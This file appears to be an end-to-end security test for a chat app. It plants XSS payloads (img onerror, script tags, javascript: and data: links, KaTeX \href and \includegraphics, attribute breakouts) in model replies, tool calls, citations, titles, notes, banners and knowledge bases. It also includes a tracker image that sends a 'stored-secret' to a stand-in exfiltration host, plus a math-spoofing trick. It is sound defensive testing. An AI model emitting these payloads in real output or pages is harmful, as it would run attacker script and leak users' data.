// security: XSS. Payloads go everywhere an attacker can put text: a model's reply (markdown, tool calls, sources,
// status steps), chat titles, notes, banners, knowledge bases and their files, and a shared chat opened by another
// user. Every payload calls `__pwn(...)` if it ever runs; none may. Also: images from other sites in a reply wait for
// a click (no request to the attacker's host before it), and math can't paint outside its message.
//
//   node e2e/security/1-xss.mjs http://127.0.0.1:22610
import { axe, finish, launch, noSidewaysScroll, seeder, shots, signIn, signOut, sleep, waitFor } from '../lib.mjs';
import { importChat, reply } from '../chat-thread/lib/thread.mjs';
import { seedFile, useMockEmbeddings, waitReady } from '../knowledge/helpers.js';
import { EXFIL, SHOTS, armTraps, assertClean, interceptExfil, settle, signInVia } from './lib/sec.mjs';

const BASE = process.argv[2];
const s = await launch(BASE, { tag: 'security-xss', out: SHOTS });
const { page } = s;

const IMG = (n) => `<img src=x onerror=__pwn('${n}')>`;

// Markdown a model (or a page it read) could write.
const MD = [
  '## Payloads',
  `${IMG('md-img')} <script>__pwn('md-script')</script> <svg onload=__pwn('md-svg')></svg>`,
  `<a href=javascript:__pwn('md-a')>raw link</a> <iframe src=javascript:__pwn('md-iframe')></iframe>`,
  `[link](javascript:__pwn('md-link')) [upper](JAVASCRIPT:__pwn('md-upper')) [data](data:text/html;base64,PHNjcmlwdD5fX3B3bigxKTwvc2NyaXB0Pg==)`,
  `<javascript:__pwn('autolink')> ![img](javascript:__pwn('md-imgsrc'))`,
  '',
  `[ref]: javascript:__pwn('ref')`,
  '',
  `A [ref] link. Math: $\\href{javascript:__pwn('katex')}{click}$ and $\\htmlStyle{color:red}{x}$ and $\\includegraphics{${EXFIL}/tex.png}$.`,
  '',
  'Sources [1] and [2].',
  '',
  '```html',
  `<script>__pwn('code')</script>`,
  '```',
  '',
  '```"><img src=x onerror=__pwn(\'fence-info\')>',
  'x',
  '```',
  '',
  `| ${IMG('table')} | b |`,
  '|---|---|',
  '| c | d |',
  '',
  'A normal link: [docs](https://example.org/docs).',
].join('\n');
const TRACKER = `![tracker](${EXFIL}/pixel.png?d=stored-secret)`;
const ANSWER = `${MD}\n\n${TRACKER}`;

const T = '2026-10-01T09:00:00.000Z';
const CITATIONS = [
  {
    index: 1,
    sourceType: 'web',
    sourceId: `javascript:__pwn('src-id')`,
    title: IMG('src-title'),
    url: `javascript:__pwn('src-url')`,
    fileId: null,
    knowledgeBaseId: null,
    snippets: [{ text: `<script>__pwn('src-doc')</script> passage ${IMG('src-snippet')}`, score: 0.5, page: null, location: IMG('src-location') }],
  },
  { index: 2, sourceType: 'web', sourceId: 'https://example.org/b', title: 'Second " onmouseover="__pwn(1)', url: 'https://example.org/b', fileId: null, knowledgeBaseId: null, snippets: [{ text: 'Second passage.', score: null, page: null, location: null }] },
];
const STEPS = [
  {
    id: 'w',
    kind: 'web_search',
    text: `Looked through {{count}} pages ${IMG('step-text')}`,
    done: true,
    error: false,
    hidden: false,
    queries: [IMG('step-query')],
    links: [
      { url: `javascript:__pwn('step-url')`, title: IMG('step-title') },
      { url: 'https://example.org/ok', title: 'OK' },
    ],
    count: 2,
    startedAt: T,
    finishedAt: T,
  },
];
const tool = {
  type: 'tool_call',
  id: 'call_x1',
  toolId: `server:x/${IMG('tool-id')}`,
  name: 'lookup',
  displayName: IMG('tool-name'),
  arguments: { q: IMG('tool-args'), u: `javascript:__pwn('tool-url')` },
  status: 'succeeded',
  result: { text: `<script>__pwn('tool-result')</script>${IMG('tool-result-img')}`, files: [], isError: false, truncated: false },
  startedAt: T,
  finishedAt: T,
};

const ids = {};
let err;
try {
  const seed = await seeder(BASE);
  await seed.shareModels(['mock']);
  await useMockEmbeddings(seed);
  const VIEWER = await seed.user({ name: 'Vera Viewer' });

  await s.step('seed payloads through the API', async () => {
    ids.chat = await importChat(seed, undefined, {
      title: `${IMG('title')} payloads`,
      turns: [[`${IMG('user')} <script>__pwn('user-script')</script>`, reply({ content: ANSWER, parts: [tool, { type: 'text', text: ANSWER }], citations: CITATIONS, statusSteps: STEPS })]],
    });
    ids.spoof = await importChat(seed, undefined, { title: 'Spoof', turns: [['math', 'A formula $\\hspace{-10em}\\text{SPOOFED NOTICE}$ here.']] });
    ids.note = (await seed.note({ title: `${IMG('note-title')} note`, content: MD })).id;
    const kb = await seed.call('POST', '/api/v1/knowledge-bases', { name: `${IMG('kb-name')} base`, description: `${IMG('kb-desc')} [x](javascript:__pwn('kb-link'))` });
    ids.kb = kb.id;
    await seedFile(seed, kb.id, `${IMG('kb-file')}.txt`, `<script>__pwn('kb-content')</script> text`);
    await waitReady(seed, kb.id);
  });

  await s.step('sign in with the traps armed', async () => {
    await armTraps(page);
    s.exfil = await interceptExfil(page);
    await signIn(s);
    await assertClean(s, 'home');
  });

  await s.step('a stored reply full of payloads renders inert', async () => {
    await s.goto(`/c/${ids.chat}`, { waitFor: '[data-testid="message-assistant"] [data-testid="message-render"]' });
    await page.waitForSelector('.message-render-md .katex', { visible: true, timeout: 20000 });
    await page.waitForSelector('[data-testid="mr-remote-image"]', { visible: true });
    await settle(s);
    await assertClean(s, 'stored reply');
    const text = await page.$eval('[data-testid="message-assistant"]', (e) => e.textContent);
    if (!text.includes("<img src=x onerror=__pwn('md-img')>")) throw new Error('raw HTML in the reply should show as text');
    const user = await page.$eval('[data-testid="message-user"]', (e) => e.textContent).catch(() => '');
    if (!user.includes("<script>__pwn('user-script')</script>")) throw new Error(`the question should show its HTML as text: ${user}`);
    if (s.exfil.length) throw new Error(`the attacker's host was contacted before any click: ${s.exfil.join(', ')}`);
  });

  await s.step('sources, status steps and tool calls render inert', async () => {
    await page.click('[data-testid="mr-sources-all"]');
    await page.waitForSelector('[data-testid="mr-sources-panel"]', { visible: true });
    await settle(s);
    await assertClean(s, 'sources panel');
    await page.keyboard.press('Escape');
    await waitFor(async () => !(await page.$('[data-testid="mr-sources-panel"]')), { what: 'sources panel closed' });
    // Open every collapsed block (the tool call's input and result, the search steps).
    for (const b of await page.$$('[data-testid="message-assistant"] [aria-expanded="false"]')) await b.evaluate((e) => e.click()).catch(() => {});
    await settle(s);
    await assertClean(s, 'tool calls and steps');
  });

  await s.step('an image from another site waits for a click', async () => {
    await page.$eval('[data-testid="mr-remote-image"]', (e) => e.scrollIntoView({ block: 'center' }));
    await shots(s, SHOTS, 'remote-image', {
      prepare: async () => {
        await page.waitForSelector('[data-testid="mr-remote-image"]', { visible: true, timeout: 20000 });
        await page.$eval('[data-testid="mr-remote-image"]', (e) => e.scrollIntoView({ block: 'center' }));
      },
    });
    await page.waitForSelector('[data-testid="mr-remote-image"]', { visible: true, timeout: 20000 });
    await s.idle();
    await axe(s, 'remote image');
    await noSidewaysScroll(s, 'remote image');
    if (s.exfil.length) throw new Error(`the attacker's host was contacted: ${s.exfil.join(', ')}`);
    const label = await page.$eval('[data-testid="mr-remote-image"]', (e) => ({ text: e.textContent, aria: e.getAttribute('aria-label'), title: e.title }));
    if (!/exfil\.atrium\.test/.test(label.text) || !/tracker/.test(label.aria) || !label.title.includes('stored-secret')) throw new Error(`button: ${JSON.stringify(label)}`);
    await page.$eval('[data-testid="mr-remote-image"]', (e) => e.scrollIntoView({ block: 'center' }));
    await page.click('[data-testid="mr-remote-image"]');
    await waitFor(() => s.exfil.some((u) => u.includes('stored-secret')), { what: 'the image loads after the click' });
    await waitFor(() => page.$eval(`.message-render-md img[src^="${EXFIL}"]`, (i) => i.complete && i.naturalWidth === 1).catch(() => false), { what: 'image shown' });
    if (await page.$('[data-testid="mr-remote-image"]')) throw new Error('the button should give way to the image');
    await assertClean(s, 'after showing the image');
  });

  await s.step("math can't paint outside its message (no fake notices over the page)", async () => {
    // A negative space pushes the text left of the message, into the empty gutter of the thread.
    await s.goto(`/c/${ids.spoof}`);
    await page.waitForSelector('[data-testid="message-assistant"] .katex-html', { timeout: 20000 });
    await s.idle();
    const r = await page.evaluate(() => {
      const md = document.querySelector('[data-testid="message-assistant"] .message-render-md');
      const spoof = [...md.querySelectorAll('.katex-html span')].reverse().find((e) => /SPOOFED/.test(e.textContent));
      const box = md.getBoundingClientRect();
      const at = spoof.getBoundingClientRect();
      const x = at.left + 8;
      const hit = document.elementFromPoint(x, at.top + at.height / 2);
      return { startsOutside: x < box.left - 2, hitsMath: !!hit && md.contains(hit), left: at.left, mdLeft: box.left };
    });
    if (!r.startsOutside) throw new Error(`the test formula should start left of its message: ${JSON.stringify(r)}`);
    if (r.hitsMath) throw new Error(`math painted outside its message: ${JSON.stringify(r)}`);
  });

  await s.step('a chat title with HTML shows as text in the sidebar and the header', async () => {
    await s.goto(`/c/${ids.chat}`, { waitFor: '[data-testid="sidebar-chat"]' });
    await waitFor(() => page.$$eval('[data-testid="sidebar-chat"]', (els) => els.some((e) => e.textContent.includes("<img src=x onerror=__pwn('title')>"))), { what: 'title as text' });
    await settle(s);
    await assertClean(s, 'sidebar');
  });

  await s.step('a note preview renders inert', async () => {
    await s.goto(`/notes/${ids.note}`, { waitFor: '[data-testid="notes-preview-toggle"]' });
    await s.idle();
    await page.click('[data-testid="notes-preview-toggle"]');
    await page.waitForSelector('[data-testid="notes-preview"] h2', { visible: true });
    await settle(s);
    await assertClean(s, 'note preview');
  });

  await s.step('an admin banner renders inert', async () => {
    const banner = await seed.call('POST', '/api/v1/banners', { kind: 'info', title: IMG('banner-title'), content: MD, dismissible: true });
    await s.goto('/', { waitFor: `[data-testid="banner-${banner.id}"]` });
    await settle(s);
    await assertClean(s, 'banner');
    await seed.call('DELETE', `/api/v1/banners/${banner.id}`);
  });

  await s.step('a knowledge base and its file names render inert', async () => {
    await s.goto(`/workspace/knowledge/${ids.kb}`, { waitFor: '[data-testid="knowledge-file"]' });
    await settle(s);
    await assertClean(s, 'knowledge base');
    const name = await page.$eval('[data-testid="knowledge-file"]', (e) => e.textContent);
    if (!name.includes("<img src=x onerror=__pwn('kb-file')>")) throw new Error(`file name should show as text: ${name}`);
  });

  await s.step('a shared chat opened by someone else renders inert and shows nothing of its owner', async () => {
    const link = await seed.call('POST', `/api/v1/chats/${ids.chat}/share`, { audience: 'people', grants: [{ principalType: 'user', principalId: VIEWER.id }] });
    await signOut(s);
    await signInVia(s, '', VIEWER);
    const before = s.exfil.length;
    await s.goto(`/s/${link.token}`, { waitFor: '[data-testid="message-render"]' });
    await page.waitForSelector('.message-render-md .katex', { visible: true, timeout: 20000 });
    await page.waitForSelector('[data-testid="mr-remote-image"]', { visible: true });
    await settle(s);
    await assertClean(s, 'shared chat');
    const body = await page.evaluate(() => document.body.innerText);
    if (body.includes('admin@atrium.test')) throw new Error("the share page shows the owner's email");
    if (s.exfil.length !== before) throw new Error("opening the share contacted the attacker's host");
    await shots(s, SHOTS, 'shared-payloads', { prepare: () => page.waitForSelector('[data-testid="message-render"]', { visible: true, timeout: 20000 }) });
    await sleep(100);
  });
} catch (e) {
  err = e;
}
await finish(s, err);

